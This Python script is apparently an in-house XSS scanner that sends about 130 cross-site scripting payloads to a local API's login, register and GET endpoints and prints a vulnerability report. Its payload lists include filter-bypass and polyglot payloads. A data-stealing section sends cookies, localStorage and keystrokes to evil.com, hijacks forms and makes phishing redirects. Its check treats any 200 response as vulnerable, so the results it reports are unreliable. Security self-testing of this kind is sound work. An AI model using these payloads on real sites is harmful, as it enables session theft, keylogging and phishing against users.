import requests
import time
from datetime import datetime

BASE_URL = "http://127.0.0.1:8000"

# ==========================================
# ADVANCED XSS TESTER
# Cyber Team - Response & Containment
# ==========================================

report = {
    "vulnerable": [],
    "reflected": [],
    "server_error": [],
    "blocked": [],
    "total": 0
}

def log(level, msg):
    icons = {
        "VULN":    "🚨",
        "REFLECT": "⚠️ ",
        "ERROR":   "🟠",
        "BLOCK":   "✅",
        "INFO":    "ℹ️ "
    }
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {icons.get(level,'•')} {msg}")

def test_payload(endpoint, method, payload, field, extra={}):
    report["total"] += 1
    try:
        body = {**extra, field: payload}
        if method == "POST":
            r = requests.post(
                f"{BASE_URL}{endpoint}",
                json=body,
                timeout=5
            )
        else:
            r = requests.get(
                f"{BASE_URL}{endpoint}",
                params={field: payload},
                timeout=5
            )

        # Check if vulnerable
        if r.status_code == 200:
            report["vulnerable"].append(
                f"{endpoint} [{field}]: {payload[:40]}"
            )
            log("VULN", f"VULNERABLE! {endpoint} → 200")

        # Check if reflected
        elif payload in r.text or payload.lower() in r.text.lower():
            report["reflected"].append(
                f"{endpoint} [{field}]: {payload[:40]}"
            )
            log("REFLECT", f"REFLECTED in response: {payload[:40]}")

        # Server error
        elif r.status_code == 500:
            report["server_error"].append(
                f"{endpoint}: {payload[:40]}"
            )
            log("ERROR", f"Server error 500: {payload[:40]}")

        # Blocked
        else:
            report["blocked"].append(payload)
            log("BLOCK", f"Blocked ({r.status_code}): {payload[:40]}")

        return r

    except Exception as e:
        log("INFO", f"ERROR: {e}")
        return None

# ==========================================
# CATEGORY 1: Basic XSS
# ==========================================
def test_basic_xss():
    print("\n" + "=" * 60)
    print("CATEGORY 1: BASIC XSS PAYLOADS")
    print("=" * 60)

    payloads = [
        "<script>alert('XSS')</script>",
        "<script>alert(1)</script>",
        "<script>alert`XSS`</script>",
        "<script>prompt('XSS')</script>",
        "<script>confirm('XSS')</script>",
        "<script>console.log('XSS')</script>",
        "<script>document.write('XSS')</script>",
        "<script>document.title='HACKED'</script>",
        "<script>window.location='http://evil.com'</script>",
        "<script>document.body.innerHTML='HACKED'</script>",
    ]

    for p in payloads:
        test_payload("/v1/login", "POST", p, "email",
                    {"password": "test", "influencer_code": "string"})
        time.sleep(0.1)

# ==========================================
# CATEGORY 2: IMG Tag XSS
# ==========================================
def test_img_xss():
    print("\n" + "=" * 60)
    print("CATEGORY 2: IMG TAG XSS")
    print("=" * 60)

    payloads = [
        "<img src=x onerror=alert('XSS')>",
        "<img src=x onerror=alert(1)>",
        "<img src=1 onerror=alert('XSS')>",
        "<img src='x' onerror='alert(1)'>",
        "<img src=\"x\" onerror=\"alert(1)\">",
        "<img/src=x onerror=alert('XSS')>",
        "<img src=x onerror=prompt('XSS')>",
        "<img src=x onerror=confirm('XSS')>",
        "<IMG SRC=x ONERROR=alert('XSS')>",
        "<img src=x onerror=javascript:alert('XSS')>",
        "<img src=`x` onerror=`alert('XSS')`>",
        "<img src=x:alert(alt) onerror=eval(src) alt=xss>",
        "<img src=# onmouseover=alert('XSS')>",
        "<img src=/ onerror=alert(2)>",
        "<img onmouseover=alert('XSS')>",
    ]

    for p in payloads:
        test_payload("/v1/login", "POST", p, "email",
                    {"password": "test", "influencer_code": "string"})
        time.sleep(0.1)

# ==========================================
# CATEGORY 3: SVG XSS
# ==========================================
def test_svg_xss():
    print("\n" + "=" * 60)
    print("CATEGORY 3: SVG TAG XSS")
    print("=" * 60)

    payloads = [
        "<svg onload=alert('XSS')>",
        "<svg/onload=alert('XSS')>",
        "<svg onload=alert(1)>",
        "<svg><script>alert('XSS')</script></svg>",
        "<svg onload=alert`XSS`>",
        "<svg onload='alert(1)'>",
        "<svg onload=\"alert(1)\">",
        "<SVG ONLOAD=alert('XSS')>",
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
        "<svg><set onbegin=alert(1) attributeName=x to=y>",
        "<svg><image href=1 onerror=alert(1)>",
        "<svg onload=&#97;&#108;&#101;&#114;&#116;(1)>",
    ]

    for p in payloads:
        test_payload("/v1/login", "POST", p, "email",
                    {"password": "test", "influencer_code": "string"})
        time.sleep(0.1)

# ==========================================
# CATEGORY 4: Event Handler XSS
# ==========================================
def test_event_handler_xss():
    print("\n" + "=" * 60)
    print("CATEGORY 4: EVENT HANDLER XSS")
    print("=" * 60)

    payloads = [
        "<body onload=alert('XSS')>",
        "<body onpageshow=alert(1)>",
        "<input onfocus=alert('XSS') autofocus>",
        "<input onmouseover=alert('XSS')>",
        "<input type=text onkeypress=alert('XSS')>",
        "<button onclick=alert('XSS')>Click</button>",
        "<div onmouseover=alert('XSS')>hover</div>",
        "<a href='javascript:alert(1)'>click</a>",
        "<a href=javascript:alert('XSS')>XSS</a>",
        "<a onmouseover=alert(1)>hover</a>",
        "<details open ontoggle=alert(1)>",
        "<select onfocus=alert(1) autofocus>",
        "<textarea onfocus=alert(1) autofocus>",
        "<keygen onfocus=alert(1) autofocus>",
        "<video><source onerror=alert(1)>",
        "<audio src=x onerror=alert(1)>",
        "<iframe onload=alert(1)>",
        "<object onerror=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<form id=x><input name=id></form><button form=x formaction=javascript:alert(1)>",
    ]

    for p in payloads:
        test_payload("/v1/login", "POST", p, "email",
                    {"password": "test", "influencer_code": "string"})
        time.sleep(0.1)

# ==========================================
# CATEGORY 5: Filter Bypass XSS
# ==========================================
def test_filter_bypass_xss():
    print("\n" + "=" * 60)
    print("CATEGORY 5: FILTER BYPASS XSS")
    print("=" * 60)

    payloads = [
        # Case mixing
        "<ScRiPt>alert('XSS')</sCrIpT>",
        "<SCRIPT>alert('XSS')</SCRIPT>",
        "<Script>alert('XSS')</Script>",

        # Space/tab bypass
        "<script >alert('XSS')</script>",
        "<script\t>alert('XSS')</script>",
        "<script\n>alert('XSS')</script>",

        # Nested tags (bypass basic filters)
        "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
        "<scr\x00ipt>alert('XSS')</scr\x00ipt>",
        "<<script>alert('XSS');//<</script>",

        # Double encoding
        "%253Cscript%253Ealert('XSS')%253C/script%253E",
        "%3Cscript%3Ealert('XSS')%3C/script%3E",

        # HTML entities
        "&#60;script&#62;alert('XSS')&#60;/script&#62;",
        "&lt;script&gt;alert('XSS')&lt;/script&gt;",
        "&#x3C;script&#x3E;alert('XSS')&#x3C;/script&#x3E;",

        # Unicode bypass
        "\u003cscript\u003ealert('XSS')\u003c/script\u003e",
        "\x3cscript\x3ealert('XSS')\x3c/script\x3e",

        # Comment bypass
        "<scr<!---->ipt>alert('XSS')</scr<!---->ipt>",
        "<!--<script>-->alert('XSS')<!--</script>-->",

        # Backtick bypass
        "<img src=`javascript:alert('XSS')`>",
        "<img src=javascript:alert('XSS')>",
    ]

    for p in payloads:
        test_payload("/v1/login", "POST", p, "email",
                    {"password": "test", "influencer_code": "string"})
        time.sleep(0.1)

# ==========================================
# CATEGORY 6: JavaScript Protocol XSS
# ==========================================
def test_javascript_protocol():
    print("\n" + "=" * 60)
    print("CATEGORY 6: JAVASCRIPT PROTOCOL XSS")
    print("=" * 60)

    payloads = [
        "javascript:alert('XSS')",
        "javascript:alert(1)",
        "javascript:prompt('XSS')",
        "JAVASCRIPT:alert('XSS')",
        "Javascript:alert('XSS')",
        "java\tscript:alert('XSS')",
        "java\nscript:alert('XSS')",
        "java&#x09;script:alert('XSS')",
        "java&#x0A;script:alert('XSS')",
        "java&#x0D;script:alert('XSS')",
        "&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(1)",
        "jAvAsCrIpT:alert('XSS')",
        "vbscript:alert('XSS')",
        "data:text/html,<script>alert('XSS')</script>",
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=",
    ]

    for p in payloads:
        test_payload("/v1/login", "POST", p, "email",
                    {"password": "test", "influencer_code": "string"})
        time.sleep(0.1)

# ==========================================
# CATEGORY 7: Cookie & Data Stealing XSS
# ==========================================
def test_data_stealing():
    print("\n" + "=" * 60)
    print("CATEGORY 7: DATA STEALING PAYLOADS")
    print("=" * 60)

    payloads = [
        # Cookie stealing
        "<script>alert(document.cookie)</script>",
        "<script>fetch('http://evil.com?c='+document.cookie)</script>",
        "<img src=x onerror=fetch('http://evil.com?c='+document.cookie)>",

        # LocalStorage stealing
        "<script>alert(localStorage.getItem('token'))</script>",
        "<script>alert(JSON.stringify(localStorage))</script>",
        "<script>fetch('http://evil.com?l='+JSON.stringify(localStorage))</script>",

        # Session stealing
        "<script>alert(sessionStorage.getItem('token'))</script>",
        "<script>alert(document.cookie+localStorage.token)</script>",

        # Keylogger
        "<script>document.onkeypress=function(e){fetch('http://evil.com?k='+e.key)}</script>",

        # Form hijack
        "<script>document.forms[0].action='http://evil.com'</script>",

        # Phishing redirect
        "<script>window.location='http://evil.com'</script>",
        "<meta http-equiv='refresh' content='0;url=http://evil.com'>",

        # DOM manipulation
        "<script>document.body.innerHTML='<h1>HACKED</h1>'</script>",
        "<script>document.title='YOU HAVE BEEN HACKED'</script>",
    ]

    for p in payloads:
        test_payload("/v1/login", "POST", p, "email",
                    {"password": "test", "influencer_code": "string"})
        time.sleep(0.1)

# ==========================================
# CATEGORY 8: Stored XSS Attempts
# ==========================================
def test_stored_xss():
    print("\n" + "=" * 60)
    print("CATEGORY 8: STORED XSS ATTEMPTS")
    print("Testing if XSS can be stored in database...")
    print("=" * 60)

    xss_usernames = [
        "<script>alert('stored XSS')</script>",
        "<img src=x onerror=alert('stored')>",
        "'\"><script>alert(1)</script>",
        "<svg onload=alert('stored')>",
        "test<script>alert(1)</script>test",
    ]

    for username in xss_usernames:
        r = test_payload("/v1/register", "POST", username, "username", {
            "email": f"xsstest{report['total']}@test.com",
            "password": "TestPass123!",
            "influencer_code": "string"
        })

        if r and r.status_code in [200, 201]:
            report["vulnerable"].append(
                f"STORED XSS in username: {username[:40]}"
            )
            log("VULN", f"STORED XSS ACCEPTED: {username[:40]}")
        time.sleep(0.2)

# ==========================================
# CATEGORY 9: DOM Based XSS via URL
# ==========================================
def test_dom_xss():
    print("\n" + "=" * 60)
    print("CATEGORY 9: DOM BASED XSS via URL params")
    print("=" * 60)

    dom_payloads = [
        "<script>alert('DOM XSS')</script>",
        "<img src=x onerror=alert('DOM')>",
        "'-alert(1)-'",
        "\"-alert(1)-\"",
        "</script><script>alert(1)</script>",
        "';alert('XSS')//",
        "\";alert('XSS')//",
        "</title><script>alert(1)</script>",
    ]

    endpoints_with_params = [
        "/api/stock/{}",
        "/api/reddit/subreddit/{}",
        "/api/government/country/{}",
    ]

    for endpoint_template in endpoints_with_params:
        for payload in dom_payloads[:4]:
            endpoint = endpoint_template.format(
                requests.utils.quote(payload)
            )
            r = None
            try:
                report["total"] += 1
                r = requests.get(
                    f"{BASE_URL}{endpoint}",
                    timeout=5
                )
                if r.status_code == 200 and payload in r.text:
                    report["reflected"].append(
                        f"DOM XSS reflected: {endpoint[:50]}"
                    )
                    log("REFLECT", f"DOM XSS REFLECTED: {endpoint[:50]}")
                else:
                    log("BLOCK", f"Safe ({r.status_code}): {payload[:30]}")
            except Exception as e:
                pass
            time.sleep(0.1)

# ==========================================
# CATEGORY 10: Polyglot XSS
# ==========================================
def test_polyglot_xss():
    print("\n" + "=" * 60)
    print("CATEGORY 10: POLYGLOT XSS")
    print("Most advanced - works in multiple contexts...")
    print("=" * 60)

    polyglots = [
        # Works in HTML, JS, and URL contexts
        "javascript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror=alert('XSS') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('XSS')//",

        # Multi-context polyglot
        "'`\"--></style></script><script>alert('XSS')</script>",

        # Polyglot that works everywhere
        "\";alert('XSS');//",
        "'-alert('XSS')-'",
        "\"onmouseover=alert(1) x=\"",

        # HTML breaking polyglot
        "--><script>alert('XSS')</script>",
        "-->alert('XSS')/*",
        "</script><script>alert('XSS')</script>",
        "</title><script>alert('XSS')</script>",
        "</textarea><script>alert('XSS')</script>",
        "</style><script>alert('XSS')</script>",

        # Template literal bypass
        "${alert('XSS')}",
        "#{alert('XSS')}",
        "{{alert('XSS')}}",
        "<%alert('XSS')%>",
    ]

    for p in polyglots:
        test_payload("/v1/login", "POST", p, "email",
                    {"password": "test", "influencer_code": "string"})
        time.sleep(0.1)

# ==========================================
# FINAL REPORT
# ==========================================
def final_report():
    # Stability check
    print("\n" + "=" * 60)
    print("STABILITY CHECK")
    print("=" * 60)
    try:
        r = requests.get(f"{BASE_URL}/v1/health")
        print(f"✅ System Health: {r.status_code} - STILL RUNNING!")
    except:
        print("❌ SYSTEM MAY BE DOWN!")

    print("\n" + "=" * 60)
    print("📋 ADVANCED XSS FULL REPORT")
    print("=" * 60)
    print(f"Total Payloads Tested: {report['total']}")
    print(f"🚨 Vulnerable:     {len(report['vulnerable'])}")
    print(f"⚠️  Reflected:      {len(report['reflected'])}")
    print(f"🟠 Server Errors:  {len(report['server_error'])}")
    print(f"✅ Blocked:        {len(report['blocked'])}")

    if report["vulnerable"]:
        print("\n🚨 CRITICAL - VULNERABLE TO XSS:")
        for v in report["vulnerable"]:
            print(f"   • {v}")

    if report["reflected"]:
        print("\n⚠️  REFLECTED XSS FOUND:")
        for v in report["reflected"]:
            print(f"   • {v}")

    if report["server_error"]:
        print("\n🟠 PAYLOADS CAUSING SERVER ERRORS:")
        for v in report["server_error"]:
            print(f"   • {v}")

    total_issues = len(report["vulnerable"]) + len(report["reflected"])
    print("\n" + "=" * 60)
    if total_issues == 0:
        print("✅ SYSTEM IS SECURE AGAINST XSS!")
        print("✅ All XSS payloads blocked!")
        print("✅ No reflected XSS found!")
        print("✅ No stored XSS found!")
    else:
        print(f"🚨 {total_issues} XSS VULNERABILITIES FOUND!")

    print("=" * 60)
    print("CYBER TEAM - Response & Containment")
    print(f"Completed: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("=" * 60)

# ==========================================
# RUN ALL CATEGORIES
# ==========================================
if __name__ == "__main__":
    print("=" * 60)
    print("🔐 ADVANCED XSS TESTER")
    print("   Cyber Team - Response & Containment")
    print(f"   Target: {BASE_URL}")
    print(f"   Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("=" * 60)

    test_basic_xss()
    time.sleep(1)
    test_img_xss()
    time.sleep(1)
    test_svg_xss()
    time.sleep(1)
    test_event_handler_xss()
    time.sleep(1)
    test_filter_bypass_xss()
    time.sleep(1)
    test_javascript_protocol()
    time.sleep(1)
    test_data_stealing()
    time.sleep(1)
    test_stored_xss()
    time.sleep(1)
    test_dom_xss()
    time.sleep(1)
    test_polyglot_xss()

    final_report()